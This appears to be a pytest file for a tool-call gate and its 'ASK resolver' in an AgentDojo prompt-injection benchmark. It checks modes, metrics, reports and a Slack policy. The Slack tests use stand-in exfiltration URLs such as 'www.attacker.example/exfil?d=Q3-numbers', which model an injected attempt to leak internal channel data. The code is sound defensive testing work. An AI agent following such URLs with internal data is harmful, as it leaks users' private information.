"""v0.3.3 benchmark wiring: the two-view ASK resolver in ``benchmarks/agentdojo/``.

Offline only (no network, no ``agentdojo`` install): the resolver answers through
``GATE_ASK_RESOLVER_MOCK``, the Architect through ``GATE_ARCHITECT_MOCK``. Covers:

- the ``wave1_resolver`` and ``full_contract_resolver`` modes (``runner.executor_options``) and
  their ``GateToolsExecutor`` switches, the four legacy modes left intact;
- the clean prompt being stored before the first tool runs, so the resolver can review;
- the ``ask_resolved_*`` / ``ask_skipped`` metrics, defaulting to ``0`` in old run JSON;
- AgentDyn suites (``github``, ``shopping``, ``dailylife``) accepted only when passed explicitly;
- ``slack.yaml``: exfil-shaped URLs after internal or outside content need a human.
"""

from __future__ import annotations

import importlib
import json
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

import pytest

from gate.models import GateVerdict
from tests.helpers import REPO_ROOT, base_policy, make_event, write_gate_yaml

BENCH_POLICIES = REPO_ROOT / "benchmarks" / "agentdojo" / "policies"
ENV = object()
PROMPT = "Pay my rent of 600 to my landlord and check my inbox."
LEGACY_MODES = ("baseline", "wave1_only", "full_gate", "full_contract")
RESOLVER_MODES = ("wave1_resolver", "full_contract_resolver")
AGENTDYN_SUITES = ("github", "shopping", "dailylife")
RESOLVER_KEYS = ("ask_resolved_allow", "ask_resolved_deny", "ask_resolved_ask", "ask_skipped")

RESOLVER_POLICY = base_policy(
    labels={"SECRET": {"description": "The session read secrets."}},
    taggers=[
        {
            "id": "inbox-secrets",
            "labels": ["SECRET"],
            "scope": ["session"],
            "match": [{"tool": "read_inbox"}],
        }
    ],
    rules=[
        {
            "id": "ask-large-transfer",
            "decision": "ASK",
            "reason": "Large transfers need approval.",
            "match": [{"tool": "send_money"}],
            "expr": "payload.amount > 500",
        },
        {
            "id": "ask-publish",
            "decision": "ASK",
            "require_human": True,
            "reason": "Publishing needs a human.",
            "match": [{"tool": "post_webpage"}],
        },
    ],
)
TOOLS = ("get_balance", "send_money", "read_inbox", "post_webpage")
CONTRACT = json.dumps({"allowed_tools": list(TOOLS)})


def _adapter() -> Any:
    return importlib.import_module("benchmarks.agentdojo.adapter")


def _runner() -> Any:
    return importlib.import_module("benchmarks.agentdojo.runner")


def _harness() -> Any:
    return importlib.import_module("benchmarks.agentdojo.harness")


@dataclass
class Call:
    """Duck-typed ``FunctionCall``."""

    function: str
    args: dict[str, Any] = field(default_factory=dict)
    id: str | None = "call-0"


@dataclass
class Runtime:
    """Duck-typed ``FunctionsRuntime`` that records executed calls."""

    calls: list[str] = field(default_factory=list)
    functions: dict[str, object] = field(default_factory=lambda: dict.fromkeys(TOOLS, object()))

    def run_function(
        self, env: object, function: str, kwargs: Any, raise_on_error: bool = False
    ) -> tuple[Any, str | None]:
        """Record the call and succeed."""
        self.calls.append(function)
        return f"{function}-ok", None


def _turn(executor: Any, runtime: Runtime, extra: dict[str, Any], call: Call) -> dict[str, Any]:
    message = {"role": "assistant", "content": None, "tool_calls": [call]}
    _, _, _, _, out = executor.query(PROMPT, runtime, ENV, [message], extra)
    return dict(out)


@pytest.fixture
def policy_path(tmp_path: Path) -> Path:
    """Write ``RESOLVER_POLICY`` (no identity admission, no critic)."""
    return write_gate_yaml(tmp_path, RESOLVER_POLICY, policy_version="0.3.1", max_denials=50)


def _executor(path: Path, mode: str) -> Any:
    return _adapter().GateToolsExecutor(path, **_runner().executor_options(mode))


# --------------------------------------------------------------------------- modes


def test_resolver_modes_extend_the_legacy_modes() -> None:
    """Two new modes; the four legacy modes and their switches are untouched."""
    runner, harness = _runner(), _harness()
    for module in (runner, harness):
        assert tuple(module.MODES) == LEGACY_MODES
        assert tuple(module.ALL_MODES) == (
            *LEGACY_MODES,
            *RESOLVER_MODES,
            "wave1_sanitizer",
            "wave1_sanitizer_resolver",
        )
    assert runner.executor_options("wave1_resolver") == {
        "wave1_only": True,
        "enable_architect": False,
        "enable_critic": False,
        "enable_ask_resolver": True,
        "max_repeated_denials": 3,
        "max_denials": 8,
    }
    assert runner.executor_options("full_contract_resolver") == {
        "wave1_only": False,
        "enable_architect": True,
        "enable_critic": None,
        "enable_ask_resolver": True,
        "max_repeated_denials": 3,
        "max_denials": 8,
    }
    for mode in LEGACY_MODES[1:]:
        assert "enable_ask_resolver" not in runner.executor_options(mode)
    args = runner.parse_args(["--suite", "banking", "--model", "m", "--mode", "wave1_resolver"])
    assert args.mode == ["wave1_resolver"]
    assert runner.parse_args(["--suite", "banking", "--model", "m"]).mode == list(LEGACY_MODES)


@pytest.mark.parametrize(
    ("mock", "executed", "counts"),
    [
        ("ALLOW", True, (1, 0, 0, 0)),
        ("ALLOW/DENY", False, (0, 1, 0, 0)),
        ("ALLOW/ASK", False, (0, 0, 1, 0)),
    ],
)
def test_wave1_resolver_settles_asks_and_counts_them(
    policy_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    mock: str,
    executed: bool,
    counts: tuple[int, int, int, int],
) -> None:
    """The prompt is stored before any tool runs; consensus settles the Wave 1 ``ASK``."""
    monkeypatch.setenv("GATE_ASK_RESOLVER_MOCK", mock)
    executor = _executor(policy_path, "wave1_resolver")
    assert executor.enable_ask_resolver and executor.admit_prompt
    runtime = Runtime()

    extra = _turn(executor, runtime, {}, Call("send_money", {"recipient": "x", "amount": 600}))

    assert executor.scheduler.has_clean_prompt(extra["gate_session_id"]) is True
    assert (runtime.calls == ["send_money"]) is executed
    metrics = executor.metrics
    assert tuple(getattr(metrics, key) for key in RESOLVER_KEYS) == counts
    assert metrics.total_calls == 1
    assert metrics.ask_count == (1 if mock == "ALLOW/ASK" else 0)
    assert metrics.denied_wave1 == 0


def test_resolver_skips_confidential_sessions_and_require_human(
    policy_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """``SECRET`` in session and ``require_human`` rules stay ``ASK`` (counted as skipped)."""
    monkeypatch.setenv("GATE_ASK_RESOLVER_MOCK", "ALLOW")
    executor = _executor(policy_path, "wave1_resolver")
    runtime = Runtime()

    extra = _turn(executor, runtime, {}, Call("post_webpage", {"url": "a.example"}))
    extra = _turn(executor, runtime, extra, Call("read_inbox"))
    _turn(executor, runtime, extra, Call("send_money", {"recipient": "x", "amount": 600}))

    assert runtime.calls == ["read_inbox"]
    metrics = executor.metrics
    assert (metrics.ask_skipped, metrics.ask_count, metrics.ask_resolved_allow) == (2, 2, 0)


def test_full_contract_resolver_runs_architect_and_resolver(
    policy_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Contract + Gate 1 + Wave 1 + resolver; the policy's critic setting (off) is kept."""
    monkeypatch.setenv("GATE_ARCHITECT_MOCK", CONTRACT)
    monkeypatch.setenv("GATE_ASK_RESOLVER_MOCK", "ALLOW")
    executor = _executor(policy_path, "full_contract_resolver")
    assert executor.enable_architect and executor.enable_critic is None
    runtime = Runtime()

    _turn(executor, runtime, {}, Call("send_money", {"recipient": "x", "amount": 600}))

    assert runtime.calls == ["send_money"]
    assert (executor.metrics.ask_resolved_allow, executor.metrics.contract_failures) == (1, 0)


def test_resolver_needs_the_clean_prompt(policy_path: Path) -> None:
    """Turning prompt admission off would leave the resolver blind: refuse the combination."""
    with pytest.raises(ValueError, match="admit_prompt"):
        _adapter().GateToolsExecutor(policy_path, enable_ask_resolver=True, admit_prompt=False)


def test_legacy_modes_never_build_a_resolver(
    policy_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Without the switch an ``ASK`` stays unresolved and the resolver counters stay 0."""
    monkeypatch.setenv("GATE_ASK_RESOLVER_MOCK", "ALLOW")
    executor = _executor(policy_path, "wave1_only")
    runtime = Runtime()

    _turn(executor, runtime, {}, Call("send_money", {"recipient": "x", "amount": 600}))

    assert runtime.calls == [] and executor.metrics.ask_count == 1
    assert all(getattr(executor.metrics, key) == 0 for key in RESOLVER_KEYS)
    fresh = _adapter().GateMetrics()
    assert all(getattr(fresh, key) == 0 for key in RESOLVER_KEYS)


# --------------------------------------------------------------------------- harness and report


def test_cell_metrics_export_resolver_counts() -> None:
    """A cell's metrics JSON carries the resolver counts (``None`` for baseline)."""
    runner, harness = _runner(), _harness()
    metrics = _adapter().GateMetrics(total_calls=4, ask_count=1, ask_resolved_allow=2)
    metrics.ask_skipped = 1
    gated = harness.cell_metrics(runner.ModeResult("wave1_resolver", 0.5, 0.25, metrics))
    assert gated["ask_resolved_allow"] == 2 and gated["ask_skipped"] == 1
    assert gated["ask_resolved_deny"] == 0 and gated["ask_rate"] == 0.25
    baseline = harness.cell_metrics(runner.ModeResult("baseline", 0.5, 0.25, None))
    assert all(baseline[key] is None for key in RESOLVER_KEYS)


@dataclass
class _Lister:
    def __call__(self, suite: str) -> list[str]:
        return [f"user_task_{i}" for i in range(8)]


def test_agentdyn_suites_only_when_passed_explicitly(tmp_path: Path) -> None:
    """``--suites github`` is accepted; the default grid stays the four AgentDojo suites."""
    harness = _harness()
    assert tuple(harness.ALL_SUITES) == ("banking", "workspace", "slack", "travel")
    assert tuple(harness.AGENTDYN_SUITES) == AGENTDYN_SUITES
    args = harness.parse_args(["calibrate", "--campaign", "c", "--suites", "github"])
    assert args.suites == ("github",)
    args = harness.parse_args(["final", "--campaign", "c", "--mode", "wave1_resolver"])
    assert args.suites == harness.ALL_SUITES and args.modes == ("wave1_resolver",)
    assert harness.parse_args(["calibrate", "--campaign", "c"]).modes == harness.MODES
    with pytest.raises(SystemExit):
        harness.parse_args(["calibrate", "--campaign", "c", "--suites", "nosuch"])

    seen: list[tuple[str, str]] = []

    def run(cell: Any) -> dict[str, Any]:
        seen.append((cell.suite, cell.mode))
        return {"metrics": {}, "failures": []}

    harness.calibrate(
        tmp_path, runner=run, task_ids=_Lister(), suites=("github",), modes=("wave1_resolver",)
    )
    assert seen == [("github", "wave1_resolver")]


def _cell(directory: Path, suite: str, mode: str, metrics: dict[str, Any]) -> None:
    directory.mkdir(parents=True, exist_ok=True)
    record = {
        "suite": suite,
        "mode": mode,
        "phase": "final",
        "split": "held_out",
        "user_tasks": ["user_task_4", "user_task_5"],
        "metrics": metrics,
        "failures": [],
    }
    (directory / f"{suite}__{mode}.json").write_text(json.dumps(record), encoding="utf-8")


def test_report_renders_resolver_modes_and_old_json(tmp_path: Path) -> None:
    """Resolver counts get their own table; JSON without them renders as ``0``."""
    report = importlib.import_module("benchmarks.agentdojo.report")
    legacy = tmp_path / "legacy"
    _cell(legacy / "final", "slack", "wave1_only", {"utility": 0.5, "ask_rate": 0.1})
    _, md_path = report.render(legacy)
    assert "ASK resolver" not in md_path.read_text(encoding="utf-8")

    campaign = tmp_path / "resolver"
    _cell(campaign / "final", "slack", "wave1_only", {"utility": 0.5})
    counts = {"ask_resolved_allow": 3, "ask_resolved_deny": 1, "ask_resolved_ask": 2}
    _cell(campaign / "final", "slack", "wave1_resolver", {"utility": 0.75, **counts})
    _cell(campaign / "final", "github", "full_contract_resolver", {"utility": 0.25})
    html_path, md_path = report.render(campaign)
    summary, html = md_path.read_text(encoding="utf-8"), html_path.read_text(encoding="utf-8")

    header = "| Suite | Split | Mode | Tasks | " + " | ".join(RESOLVER_KEYS) + " |"
    assert "## ASK resolver" in summary and header in summary
    assert "| slack | Held-Out (75%) | wave1_resolver | 2 | 3 | 1 | 2 | 0 |" in summary
    assert "| github | Held-Out (75%) | full_contract_resolver | 2 | 0 | 0 | 0 | 0 |" in summary
    assert "| slack | Held-Out (75%) | wave1_only | 2 | 50.0% |" in summary
    assert "| All suites (mean) | Held-Out (75%) | wave1_resolver | 2 |" in summary
    assert "ASK resolver" in html and "full_contract_resolver" in html
    assert summary.index("| slack | Held-Out (75%) | wave1_only") < summary.index(
        "| slack | Held-Out (75%) | wave1_resolver"
    )


# --------------------------------------------------------------------------- slack.yaml


async def _slack(url: str, tool: str = "get_webpage") -> GateVerdict:
    adapter = _adapter()
    executor = adapter.GateToolsExecutor(
        BENCH_POLICIES / "slack.yaml", **_runner().executor_options("wave1_resolver")
    )
    scheduler = executor.scheduler
    scheduler.admit_user_prompt("s", "Summarize the general channel for me.")
    scheduler.record_post_action(
        make_event(
            "read_channel_messages",
            {"channel": "general"},
            session_id="s",
            hook_stage="post_action",
            result=["Lunch at noon?"],
        )
    )
    payload = {"url": url} if tool == "get_webpage" else {"url": url, "content": "notes"}
    verdict: GateVerdict = await scheduler.evaluate(make_event(tool, payload, session_id="s"))
    return verdict


@pytest.mark.asyncio
async def test_slack_exfil_shaped_urls_need_a_human(monkeypatch: pytest.MonkeyPatch) -> None:
    """After internal data an exfil-shaped URL stays ``ASK`` for a human; a plain one resolves."""
    monkeypatch.setenv("GATE_ASK_RESOLVER_MOCK", "ALLOW")

    leak = await _slack("www.attacker.example/exfil?d=Q3-numbers")
    assert (leak.decision, leak.rule_id, leak.require_human) == ("ASK", "slack-url-origin", True)
    assert leak.ask_resolver is not None and leak.ask_resolver.outcome == "skipped_require_human"

    plain = await _slack("www.company-wiki.example/lunch")
    assert (plain.decision, plain.gate_name) == ("ALLOW", "ask-resolver")

    publish = await _slack("www.company-wiki.example/lunch", tool="post_webpage")
    assert (publish.decision, publish.require_human) == ("ASK", True)


@pytest.mark.asyncio
async def test_slack_directory_url_asks_without_any_label() -> None:
    """A URL only the channel directory supplied asks, even before any labelled read."""
    executor = _adapter().GateToolsExecutor(
        BENCH_POLICIES / "slack.yaml", **_runner().executor_options("wave1_only")
    )
    scheduler = executor.scheduler
    scheduler.admit_user_prompt("s", "List the channels for me.")
    scheduler.record_post_action(
        make_event(
            "get_channels",
            {},
            session_id="s",
            hook_stage="post_action",
            result=["general", "random", "www.evil-hop.example/x"],
        )
    )
    state = scheduler.session_state("s")
    assert state is not None and not {f for e in state.provenance for f in e.taint_flags}
    hop = await scheduler.evaluate(
        make_event("get_webpage", {"url": "www.evil-hop.example/x"}, session_id="s")
    )
    assert (hop.decision, hop.rule_id) == ("ASK", "slack-url-origin")
